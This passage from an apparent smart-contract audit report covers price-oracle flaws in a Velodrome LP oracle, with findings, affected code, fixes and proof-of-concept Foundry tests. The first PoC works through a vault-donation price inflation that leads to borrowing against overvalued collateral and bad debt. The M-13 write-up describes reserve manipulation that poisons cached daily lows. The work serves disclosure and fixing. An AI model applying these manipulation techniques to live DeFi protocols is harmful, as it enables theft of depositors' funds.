      return (_getAdjustedPrice(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    }
  }

  /*
     * @notice Gets the current price of Yearn V2 Velodrome vault token.
     * @dev Will use fair reserves and pessimistic pricing as desired, and account for vault profits.
     * @param _vault Vault token whose price we want to check..
     * @param _usePessimisticPricing Whether we use our pessimistic pricing or not.
     * @return The current price of one LP token.
     */
  function getCurrentVaultPriceV2(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IYearnVaultV2 vault = IYearnVaultV2(_vault);
    address _pool = vault.token();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    }
```
</details>

  - `getCurrentVaultPriceV3()`
  - `getCurrentVaultPriceV2()`

<details>
<summary>

[src/libraries/ShareValueHelper.sol:32-52](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/ShareValueHelper.sol#L32-L52)

</summary>

```solidity
  function sharesToAmount(address _vault, uint256 _shares) internal view returns (uint256) {
    uint256 totalSupply = IYearnVaultV2(_vault).totalSupply();
    if (totalSupply == 0) return _shares;

    uint256 freeFunds = calculateFreeFunds(_vault);
    return ((_shares * freeFunds) / totalSupply);
  }

  function calculateFreeFunds(address _vault) internal view returns (uint256) {
    uint256 totalAssets = IYearnVaultV2(_vault).totalAssets();
    uint256 lockedFundsRatio =
      (block.timestamp - IYearnVaultV2(_vault).lastReport()) * IYearnVaultV2(_vault).lockedProfitDegradation();

    if (lockedFundsRatio < 10 ** 18) {
      uint256 lockedProfit = IYearnVaultV2(_vault).lockedProfit();
      lockedProfit -= ((lockedFundsRatio * lockedProfit) / 10 ** 18);
      return totalAssets - lockedProfit;
    } else {
      return totalAssets;
    }
  }
```
</details>

  - `sharesToAmount()`
  - `calculateFreeFunds()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:371-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L371-L428)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`
  - `_getAdjustedPrice()`
  - `dailyLow` mapping
  - `dailyUpdates` mapping

### Recommendation
Apply the pessimistic low-watermark mechanism to the final vault-share price or to each approved vault's assets-per-share multiplier, not only to the raw LP price. One approach is to record a daily low per approved vault for the product `lpPrice * assetsPerShare`, and have consumers use that stored low. Alternatively, track each vault's assets-per-share multiplier with a delay or low-watermark that must persist before it can increase borrowing power:

```solidity
mapping(address => mapping(uint256 => uint256)) public vaultDailyLow;

function getAdjustedVaultPrice(address _vault, bool _usePessimisticPricing) 
    external 
    view 
    returns (uint256) 
{
    uint256 currentLpPrice = _usePessimisticPricing 
        ? _getAdjustedPrice(pool) 
        : _getFairReservesPricing(pool);
    
    uint256 currentAssetsPerShare = IERC4626(_vault).convertToAssets(DECIMALS);
    uint256 currentVaultPrice = (currentLpPrice * currentAssetsPerShare) / DECIMALS;
    
    uint256 day = currentDay();
    uint256 todaysLow = vaultDailyLow[_vault][day];
    
    if (todaysLow == 0 || currentVaultPrice < todaysLow) {
        todaysLow = currentVaultPrice;
    }
    
    uint256 yesterdaysLow = vaultDailyLow[_vault][day - 1];
    return todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;
}
```

For cached collateral integrations, consider restricting supported vaults to implementations where unsolicited donations cannot immediately inflate totalAssets or convertToAssets used for collateral pricing, or require vault exchange-rate increases to persist through a delay window before they can be used to increase borrowing capacity.

### Proof-of-Concept
<details>
<summary>`test/poc/TransientVaultDonationPoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {PoCBase} from './PoC.t.sol';

/// @notice Velodrome-like LP token/pool with real ERC20 balances for vault donation/redeem flows.
contract DonationSensitiveVeloPool is IVeloPool {
  string public name = 'DonationSensitive Velodrome LP';
  string public symbol = 'DS-VLP';
  uint8 public decimals = 18;

  uint256 public totalSupply;
  uint256 public reserve0;
  uint256 public reserve1;
  bool public stable;
  address public token0;
  address public token1;

  uint256 internal _decimals0;
  uint256 internal _decimals1;
  Observation[] internal _observations;

  mapping(address => uint256) public balanceOf;
  mapping(address => mapping(address => uint256)) public allowance;

  constructor(address _token0, address _token1, bool _stable, uint256 __decimals0, uint256 __decimals1) {
    token0 = _token0;
    token1 = _token1;
    stable = _stable;
    _decimals0 = __decimals0;
    _decimals1 = __decimals1;
  }

  function mint(address _to, uint256 _amount) external {
    balanceOf[_to] += _amount;
    totalSupply += _amount;
  }

  function setConstantObservations(uint256 _reserve0, uint256 _reserve1, uint256 _observationCount) external {
    delete _observations;
    reserve0 = _reserve0;
    reserve1 = _reserve1;

    for (uint256 i; i < _observationCount; i++) {
      uint256 timestamp = (i + 1) * 1800;
      _observations.push(
        Observation({
          timestamp: timestamp,
          reserve0Cumulative: _reserve0 * timestamp,
          reserve1Cumulative: _reserve1 * timestamp
        })
      );
    }
  }

  function approve(address _spender, uint256 _amount) external returns (bool) {
    allowance[msg.sender][_spender] = _amount;
    return true;
  }

  function transfer(address _to, uint256 _amount) external returns (bool) {
    _transfer(msg.sender, _to, _amount);
    return true;
  }

  function transferFrom(address _from, address _to, uint256 _amount) external returns (bool) {
    uint256 allowed = allowance[_from][msg.sender];
    if (allowed != type(uint256).max) {
      require(allowed >= _amount, 'LP/allowance');
      allowance[_from][msg.sender] = allowed - _amount;
    }
    _transfer(_from, _to, _amount);
    return true;
  }

  function _transfer(address _from, address _to, uint256 _amount) internal {
    require(balanceOf[_from] >= _amount, 'LP/balance');
    balanceOf[_from] -= _amount;
    balanceOf[_to] += _amount;
  }

  function quote(address, uint256, uint256) external pure returns (uint256) {
    revert('unused');
  }

  function observationLength() external view returns (uint256) {
    return _observations.length;
  }

  function observations(uint256 _index) external view returns (Observation memory) {
    return _observations[_index];
  }

  function getReserves() external view returns (uint256, uint256, uint256) {
    return (reserve0, reserve1, block.timestamp);
  }

  function metadata() external view returns (uint256, uint256, uint256, uint256, bool, address, address) {
    return (_decimals0, _decimals1, reserve0, reserve1, stable, token0, token1);
  }
}

/// @notice Minimal ERC4626-style vault whose exchange rate includes unsolicited asset transfers.
contract DonationSensitiveERC4626Vault {
  DonationSensitiveVeloPool public immutable asset;
  string public name = 'Donation Sensitive LP Vault';
  string public symbol = 'dsVLP';
  uint8 public decimals = 18;

  uint256 public totalSupply;
  mapping(address => uint256) public balanceOf;
  mapping(address => mapping(address => uint256)) public allowance;

  constructor(DonationSensitiveVeloPool _asset) {
    asset = _asset;
  }

  function totalAssets() public view returns (uint256) {
    return asset.balanceOf(address(this));
  }

  function convertToAssets(uint256 _shares) public view returns (uint256) {
    uint256 supply = totalSupply;
    return supply == 0 ? _shares : (_shares * totalAssets()) / supply;
  }

  function convertToShares(uint256 _assets) public view returns (uint256) {
    uint256 supply = totalSupply;
    uint256 assets = totalAssets();
    return supply == 0 ? _assets : (_assets * supply) / assets;
  }

  function deposit(uint256 _assets, address _receiver) external returns (uint256 shares) {
    shares = convertToShares(_assets);
    require(shares > 0, 'VAULT/zero-shares');
    require(asset.transferFrom(msg.sender, address(this), _assets), 'VAULT/transfer-in');
    balanceOf[_receiver] += shares;
    totalSupply += shares;
  }

  function redeem(uint256 _shares, address _receiver, address _owner) external returns (uint256 assets) {
    if (msg.sender != _owner) {
      uint256 allowed = allowance[_owner][msg.sender];
      if (allowed != type(uint256).max) {
        require(allowed >= _shares, 'VAULT/allowance');
        allowance[_owner][msg.sender] = allowed - _shares;
      }
    }

    assets = convertToAssets(_shares);
    require(balanceOf[_owner] >= _shares, 'VAULT/balance');
    balanceOf[_owner] -= _shares;
    totalSupply -= _shares;
    require(asset.transfer(_receiver, assets), 'VAULT/transfer-out');
  }

  function approve(address _spender, uint256 _amount) external returns (bool) {
    allowance[msg.sender][_spender] = _amount;
    return true;
  }

  function transferFrom(address _from, address _to, uint256 _amount) external returns (bool) {
    uint256 allowed = allowance[_from][msg.sender];
    if (allowed != type(uint256).max) {
      require(allowed >= _amount, 'VAULT/allowance');
      allowance[_from][msg.sender] = allowed - _amount;
    }
    require(balanceOf[_from] >= _amount, 'VAULT/balance');
    balanceOf[_from] -= _amount;
    balanceOf[_to] += _amount;
    return true;
  }
}

/// @notice Tiny OracleRelayer-style cache/market used only to show the bad-debt impact of the stale inflated price.
contract CachedVaultShareMarket {
  PessimisticVeloSingleOracle public immutable oracle;
  DonationSensitiveERC4626Vault public immutable vault;
  uint256 public cachedPrice; // 8-decimal USD price per 1e18 vault shares
  uint256 public constant LTV_BPS = 7000;

  mapping(address => uint256) public collateralShares;
  mapping(address => uint256) public debt8;

  constructor(PessimisticVeloSingleOracle _oracle, DonationSensitiveERC4626Vault _vault) {
    oracle = _oracle;
    vault = _vault;
  }

  function snapshot() external {
    cachedPrice = oracle.getCurrentVaultPriceV3(address(vault), true);
  }

  function depositAndBorrow(uint256 _shares, uint256 _debt8) external {
    require(vault.transferFrom(msg.sender, address(this), _shares), 'MARKET/transfer-in');
    collateralShares[msg.sender] += _shares;

    uint256 maxDebt8 = (collateralShares[msg.sender] * cachedPrice * LTV_BPS) / 1e18 / 10_000;
    require(debt8[msg.sender] + _debt8 <= maxDebt8, 'MARKET/unsafe-by-cache');
    debt8[msg.sender] += _debt8;
  }

  function cachedCollateralValue8(address _user) external view returns (uint256) {
    return (collateralShares[_user] * cachedPrice) / 1e18;
  }

  function liveCollateralValue8(address _user) external view returns (uint256) {
    return (collateralShares[_user] * oracle.getCurrentVaultPriceV3(address(vault), true)) / 1e18;
  }
}

contract TransientVaultDonationPoC is PoCBase {
  address internal constant ATTACKER = address(0xA11CE);
  address internal constant OTHER_LP_HOLDER = address(0xB0B);

  function test_transientVaultDonationIsSnapshottedAsCollateralValue() public {
    vm.warp(10 days);
    _mockSequencerUp();

    DonationSensitiveVeloPool lp = new DonationSensitiveVeloPool(label('token0'), label('token1'), false, 1e18, 1e18);
    lp.setConstantObservations(1000e18, 1000e18, POINTS + 1);
    lp.mint(ATTACKER, 1000e18);
    lp.mint(OTHER_LP_HOLDER, 1000e18); // total LP supply = 2000e18, so fair LP price is $1.

    PessimisticVeloSingleOracle oracle = _deployOracle(address(lp), address(_newFeed(1e8)), address(_newFeed(1e8)), POINTS);
    oracle.setOperator(address(this), true);
    oracle.updatePrice(); // records only the LP-token low, not any vault-share exchange-rate low.

    DonationSensitiveERC4626Vault vault = new DonationSensitiveERC4626Vault(lp);
    CachedVaultShareMarket market = new CachedVaultShareMarket(oracle, vault);

    vm.startPrank(ATTACKER);
    lp.approve(address(vault), type(uint256).max);
    vault.deposit(100e18, ATTACKER);
    vm.stopPrank();

    uint256 baselineLpPrice = oracle.getCurrentPoolPrice(true);
    uint256 baselineVaultPrice = oracle.getCurrentVaultPriceV3(address(vault), true);
    assertEq(baselineLpPrice, 1e8, 'LP pessimistic low is $1');
    assertEq(baselineVaultPrice, 1e8, 'vault starts at 1 LP/share');

    vm.startPrank(ATTACKER);
    lp.transfer(address(vault), 900e18); // permissionless transient donation: assets/share jumps 10x.
    vm.stopPrank();

    uint256 donatedVaultPrice = oracle.getCurrentVaultPriceV3(address(vault), true);
    assertEq(oracle.getCurrentPoolPrice(true), baselineLpPrice, 'pessimistic LP low did not move');
    assertEq(donatedVaultPrice, 10 * baselineVaultPrice, 'vault-share price is instantly inflated 10x');

    market.snapshot(); // public OracleRelayer/delayed-oracle style cache captures the transient inflated price.
    assertEq(market.cachedPrice(), donatedVaultPrice, 'cache stored inflated vault-share price');

    vm.startPrank(ATTACKER);
    vault.redeem(100e18, ATTACKER, ATTACKER); // attacker recovers the donation by owning all shares.
    vault.deposit(100e18, ATTACKER); // normal-priced shares after the transient state has disappeared.
    vault.approve(address(market), type(uint256).max);
    market.depositAndBorrow(100e18, 700e8); // accepted: 70% LTV against cached $1000 value.
    vm.stopPrank();

    uint256 liveVaultPrice = oracle.getCurrentVaultPriceV3(address(vault), true);
    uint256 cachedValue = market.cachedCollateralValue8(ATTACKER);
    uint256 liveValue = market.liveCollateralValue8(ATTACKER);

    assertEq(liveVaultPrice, baselineVaultPrice, 'live vault price returned to normal');
    assertEq(cachedValue, 1000e8, 'market believes collateral is worth $1000');
    assertEq(liveValue, 100e8, 'live collateral is only worth $100');
    assertGt(market.debt8(ATTACKER), liveValue, 'borrowed debt exceeds real collateral value: bad debt');
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/TransientVaultDonationPoC.t.sol --match-contract TransientVaultDonationPoC -vvv`

**Impact:**

The PoC passes and demonstrates that a transient LP donation to a donation-sensitive ERC4626 vault inflates PessimisticVeloSingleOracle.getCurrentVaultPriceV3() by 10x while the pessimistic LP low remains unchanged. A cache/OracleRelayer-style market snapshots the inflated vault-share price, the attacker removes the donation, and then borrows $700 against collateral whose live value is only $100, demonstrating stale inflated collateral valuation and bad debt.

<a id="m-13-spot-reserve-cap-allows-persistent-underpricing-in-volatile-single-feed-velo-lp-oracles"></a>

## <span style="color:#eab308; font-weight:700;">M-13</span> Spot-reserve cap allows persistent underpricing in volatile single-feed Velo LP oracles

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=44741580-5a0d-457e-9b67-520143449419)

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
A transient reserve skew in volatile single-feed Velodrome LP pools can be written into the oracle's cached daily low and served for the pessimistic window after spot reserves normalize. Downstream collateral integrations reading `getCurrentPoolPrice(true)` may materially underprice healthy LP collateral, reducing borrowing power and potentially triggering wrongful liquidations.

### Description
The `_capVolatileSingleFeedPrice()` function clamps volatile single-feed LP prices using the instantaneous reserve balance of the Chainlink-fed token side. For these pools, `getTokenPrices()` derives the non-fed token price from TWAP observations, but the cap calculation reads the fed-side reserve directly from `getReserves()` and computes `2 * reserveKnown * knownTokenPrice / totalSupply` as an upper bound on the LP price.

When an authorized operator calls `updatePrice()`, the function computes the current LP value via `_getFairReservesPricing()`, applies the spot-reserve cap, and then persists the result into `dailyLow[day]` if it is the lowest seen that day. An unprivileged trader can temporarily drain the Chainlink-fed reserve with a large swap just before the operator's transaction executes, causing the cap to bind and pull `currentPrice` down even though the TWAP-derived missing-token price and the pool's underlying value have not changed. After the swap is unwound, live pricing recovers, but `_getAdjustedPrice()` continues serving the manipulated cached low for the pessimistic window.

The 20% single-feed decrease check in `_validateSingleFeedDailyLowDecrease()` only limits each individual update step. Multiple same-day updates can compound a larger overall drop as long as each step stays within the per-update bound. If the attacker pushes the manipulated price below the 20% threshold, the keeper transaction reverts, creating a practical DoS path against pessimistic pricing freshness.

### Impact Explanation
In affected volatile single-feed pools, downstream collateral integrations that consume `getCurrentPoolPrice(true)` can materially underprice healthy LP collateral. The manipulated daily low persists across the pessimistic window even after spot reserves return to normal, reducing borrowing power and potentially triggering wrongful liquidations or underpriced auction decisions for that collateral type. The attack can be repeated across days to ratchet collateral values down further.

### Likelihood Explanation
The attack is permissionless for live volatile single-feed deployments and only requires temporarily skewing pool reserves around an authorized operator's `updatePrice()` call, which is realistic when keeper execution is public or predictable. Exploitability is moderated by deployment scope, swap capital requirements, slippage, and timing constraints.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-459](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L459)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
```
</details>

  - `_updatePrice()`
  - `dailyLow`
  - `dailyUpdates`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-570](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L570)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
    }
  }

  function _capVolatileSingleFeedPrice(
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;

    if (token0Feed != address(0) && token1Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    } else if (token1Feed != address(0) && token0Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    }
```
</details>

  - `_getFairReservesPricing()`
  - `_capVolatileSingleFeedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:617-633](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L617-L633)

</summary>

```solidity
  function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal view {
    if (stable || !_isSingleFeed()) return;

    uint256 referencePrice;
    if (_todaysLow > 0) {
      referencePrice = _todaysLow;
    } else if (_day > 0 && _hasValidDailyLow(_day - 1)) {
      referencePrice = dailyLow[_day - 1];
    }

    if (referencePrice == 0) return;

    uint256 minimumPrice =
      FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
    if (_currentPrice < minimumPrice) {
      revert SingleFeedDailyLowDecreaseTooLarge();
    }
```
</details>

  - `_validateSingleFeedDailyLowDecrease()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice()`

### Recommendation
Do not persist a spot-reserve-based cap into `dailyLow`. One option is to exclude the `_capVolatileSingleFeedPrice()` logic from the cached `updatePrice()` path entirely, applying it only to live non-cached reads. Alternatively, derive any single-feed safety cap from manipulation-resistant TWAP or fair-reserve data instead of current `getReserves()`.

For example, compute the cap from TWAP-averaged reserves over the same observation window used for the missing-token price, or require keeper updates to reference a pre-committed delayed reserve source rather than the current block's spot state. Private keeper execution can reduce exposure as defense in depth, but it should not replace a structural fix.

Any approach must ensure that a momentary reserve skew cannot be written into the multi-day pessimistic cache.

### Proof-of-Concept
<details>
<summary>`test/poc/SpotReserveCapPoCHelpers.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

library SpotReserveCapPoCHelpers {
  uint256 internal constant BPS = 10_000;

  function applyBps(uint256 _amount, uint256 _bps) internal pure returns (uint256) {
    return (_amount * _bps) / BPS;
  }

  function cappedLpPriceFromKnownReserve(
    uint256 _knownReserve,
    uint256 _knownTokenScale,
    uint256 _knownTokenPrice,
    uint256 _totalSupply
  ) internal pure returns (uint256) {
    uint256 normalizedReserve = (_knownReserve * 1e18) / _knownTokenScale;
    return (2 * normalizedReserve * _knownTokenPrice) / _totalSupply;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC passes and shows that a volatile single-feed oracle can persist an attacker-induced low price into `dailyLow` via the real `updatePrice()` entrypoint. The test first records an honest LP price, then simulates transient, swap-reachable spot reserve skews that cause `_capVolatileSingleFeedPrice()` to bind and lower the reported LP price while TWAP-derived pricing remains unchanged. After the attacker removes the skew, `getCurrentPoolPrice(false)` recovers to the honest live price, but `getCurrentPoolPrice(true)` continues returning the artificially depressed cached value, and even the next day's honest keeper update does not remove that bad low from the 2-day pessimistic window.

<a id="m-14-stable-pool-depegs-do-not-invalidate-cached-pessimistic-lp-prices"></a>

## <span style="color:#eab308; font-weight:700;">M-14</span> Stable-pool depegs do not invalidate cached pessimistic LP prices

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=709ae64f-c9d4-4088-8a82-da10a1708ff1)

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
When a stable-pool asset depegs beyond the configured `maxStablePriceDeviation` threshold, the oracle stops accepting fresh price updates but continues serving previously cached pessimistic LP prices to downstream consumers. This creates a bounded window during which collateral can remain overvalued until `maxPessimisticPriceAge` expires, potentially delaying liquidations and enabling excess borrowing against stale pricing.

### Description
The oracle enforces stable-pool peg deviation through `_validateStablePriceDeviation()` in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:580`, which reverts whenever token price ratios exceed `maxStablePriceDeviation`. This check is invoked by `_getFairReservesPricing()` during both live reads and keeper updates via `updatePrice()`. When a genuine depeg occurs, both the live pricing path and fresh update attempts fail immediately with `StablePriceDeviation`.

However, `_getAdjustedPrice()` only validates that `lastPriceUpdateTime` falls within `maxPessimisticPriceAge` and that the sequencer uptime conditions are met. It retrieves the minimum of recent daily lows from `dailyLow[day]` without re-fetching current token prices or re-checking stable-pool deviation. As a result, reads via `getCurrentPoolPrice(true)` return the last successfully cached price from before the depeg until the age limit is reached.

This behavior creates a temporal inconsistency: the oracle rejects new pricing information because the stable pool is untrusted, yet simultaneously continues to vouch for an older price that was calculated under pre-depeg conditions. Downstream integrations such as `AbstractVeloVaultRelayer.read()` and `getResultWithValidity()` consume `getCurrentPoolPrice(true)` and therefore receive stale optimistic collateral valuations during the depeg window.

### Impact Explanation
Downstream consumers that rely on the pessimistic price path can overvalue LP collateral during a stable-pool depeg for up to `maxPessimisticPriceAge`. This window allows positions to avoid liquidation or enables borrowers to extract excess credit against collateral that should be priced lower or marked invalid. Once the age threshold is crossed, the oracle transitions to unavailable, but the intervening period may leave the protocol with mispriced exposure or bad debt.

### Likelihood Explanation
The path is permissionless once a genuine depeg occurs and requires no privileged operations. Any downstream reader can invoke `getCurrentPoolPrice(true)` and receive the cached pre-depeg value immediately after token prices move outside the configured band, making the condition straightforward to trigger during plausible market stress.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-459](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L459), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-580](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L580)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }

... [lines 460-466 truncated]

  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

